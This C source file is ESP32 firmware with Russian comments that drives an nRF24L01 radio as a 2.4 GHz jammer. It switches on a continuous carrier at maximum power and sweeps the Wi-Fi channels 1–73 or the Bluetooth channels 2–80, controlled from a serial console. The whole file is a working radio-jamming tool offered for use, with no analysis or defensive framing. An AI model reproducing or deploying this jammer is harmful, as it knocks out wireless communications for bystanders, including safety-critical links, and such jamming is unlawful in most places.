#include <stdio.h>
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "driver/spi_master.h"
#include "driver/gpio.h"

static const char *TAG = "NRF_JAMMER";

// ===================== Пины NRF24L01 =====================
#define NRF_CE_PIN    4
#define NRF_CSN_PIN   5
#define NRF_SCK_PIN   18
#define NRF_MOSI_PIN  23
#define NRF_MISO_PIN  19

// ===================== Регистры NRF24L01 =====================
#define NRF_CONFIG       0x00
#define NRF_EN_AA        0x01
#define NRF_EN_RXADDR    0x02
#define NRF_SETUP_AW     0x03
#define NRF_SETUP_RETR   0x04
#define NRF_RF_CH        0x05
#define NRF_RF_SETUP     0x06
#define NRF_STATUS       0x07

#define NRF_CMD_W_REGISTER 0x20
#define NRF_CMD_R_REGISTER 0x00

// ===================== Состояние =====================
static volatile bool jamming = false;
static volatile int  mode    = 0;   // 0 = Wi-Fi, 1 = Bluetooth

static spi_device_handle_t nrf_spi;

// ===================== SPI =====================
static uint8_t nrf_read_reg(uint8_t reg)
{
    uint8_t tx[2] = { (uint8_t)(NRF_CMD_R_REGISTER | reg), 0x00 };
    uint8_t rx[2] = { 0 };
    spi_transaction_t t = {
        .length    = 16,
        .tx_buffer = tx,
        .rx_buffer = rx,
    };
    spi_device_transmit(nrf_spi, &t);
    return rx[1];
}

static void nrf_write_reg(uint8_t reg, uint8_t val)
{
    uint8_t tx[2] = { (uint8_t)(NRF_CMD_W_REGISTER | reg), val };
    spi_transaction_t t = {
        .length    = 16,
        .tx_buffer = tx,
    };
    spi_device_transmit(nrf_spi, &t);
}

static void nrf_ce_low(void)  { gpio_set_level(NRF_CE_PIN, 0); }
static void nrf_ce_high(void) { gpio_set_level(NRF_CE_PIN, 1); }

// ===================== Инициализация NRF =====================
static void nrf_init(void)
{
    spi_bus_config_t buscfg = {
        .mosi_io_num     = NRF_MOSI_PIN,
        .miso_io_num     = NRF_MISO_PIN,
        .sclk_io_num     = NRF_SCK_PIN,
        .quadwp_io_num   = -1,
        .quadhd_io_num   = -1,
        .max_transfer_sz = 32,
    };
    ESP_ERROR_CHECK(spi_bus_initialize(SPI2_HOST, &buscfg, SPI_DMA_CH_AUTO));

    spi_device_interface_config_t devcfg = {
        .clock_speed_hz = 8 * 1000 * 1000,
        .mode           = 0,
        .spics_io_num   = NRF_CSN_PIN,
        .queue_size     = 1,
    };
    ESP_ERROR_CHECK(spi_bus_add_device(SPI2_HOST, &devcfg, &nrf_spi));

    gpio_config_t io = {
        .pin_bit_mask = (1ULL << NRF_CE_PIN),
        .mode         = GPIO_MODE_OUTPUT,
    };
    gpio_config(&io);
    nrf_ce_low();

    // Power up, TX mode, CRC enabled
    nrf_write_reg(NRF_CONFIG, 0x0E);
    // No auto-ack
    nrf_write_reg(NRF_EN_AA, 0x00);
    // RX pipes off
    nrf_write_reg(NRF_EN_RXADDR, 0x00);
    // 5-byte address
    nrf_write_reg(NRF_SETUP_AW, 0x03);
    // No retries
    nrf_write_reg(NRF_SETUP_RETR, 0x00);

    // CONT_WAVE = 0x80, PLL_LOCK = 0x10, 2 Mbps = 0x08, PA_MAX = 0x06 → 0x9E
    nrf_write_reg(NRF_RF_SETUP, 0x9E);

    nrf_write_reg(NRF_RF_CH, 0x02);

    vTaskDelay(pdMS_TO_TICKS(10));

    uint8_t status = nrf_read_reg(NRF_STATUS);
    ESP_LOGI(TAG, "NRF24L01 initialized, STATUS=0x%02X", status);
}

// ===================== Constant carrier =====================
// Включает непрерывную несущую на канале, держит её hold_ms,
// затем аккуратно выключает CE, чтобы можно было переключить канал.
static void nrf_const_carrier(uint8_t channel, uint32_t hold_ms)
{
    nrf_ce_low();
    nrf_write_reg(NRF_RF_CH, channel);
    nrf_ce_high();
    vTaskDelay(pdMS_TO_TICKS(hold_ms));
    nrf_ce_low();
    vTaskDelay(pdMS_TO_TICKS(1));
}

// ===================== Задача помех =====================
static void jammer_task(void *pvParameters)
{
    while (1) {
        if (!jamming) {
            nrf_ce_low();
            vTaskDelay(pdMS_TO_TICKS(200));
            continue;
        }

        if (mode == 0) {
            // Wi-Fi: 2401..2473 МГц → каналы NRF 1..73
            for (int ch = 1; ch <= 73; ch++) {
                nrf_const_carrier((uint8_t)ch, 15);
                if (!jamming) break;
            }
        } else {
            // Bluetooth: 2402..2480 МГц → каналы NRF 2..80
            for (int ch = 2; ch <= 80; ch++) {
                nrf_const_carrier((uint8_t)ch, 15);
                if (!jamming) break;
            }
        }
    }
}

// ===================== Консоль =====================
static void console_task(void *pvParameters)
{
    ESP_LOGI(TAG, "Commands: 1=WiFi(NRF), 2=Bluetooth(NRF), 0=OFF, s=status");

    while (1) {
        int c = getchar();
        if (c == EOF) {
            vTaskDelay(pdMS_TO_TICKS(50));
            continue;
        }

        switch (c) {
            case '1':
                mode = 0;
                jamming = true;
                ESP_LOGI(TAG, "Wi-Fi jamming ON (NRF channels 1..73)");
                break;
            case '2':
                mode = 1;
                jamming = true;
                ESP_LOGI(TAG, "Bluetooth jamming ON (NRF channels 2..80)");
                break;
            case '0':
                jamming = false;
                ESP_LOGI(TAG, "Jamming OFF");
                break;
            case 's':
                ESP_LOGI(TAG, "Status: mode=%s jamming=%s",
                         mode == 0 ? "WiFi" : "BT",
                         jamming ? "ON" : "OFF");
                break;
            default:
                break;
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
}

// ===================== Точка входа =====================
void app_main(void)
{
    nrf_init();

    xTaskCreate(jammer_task,  "jammer",  8192, NULL, 5, NULL);
    xTaskCreate(console_task, "console", 4096, NULL, 4, NULL);

    ESP_LOGI(TAG, "System ready. NRF-only autonomous jammer.");
}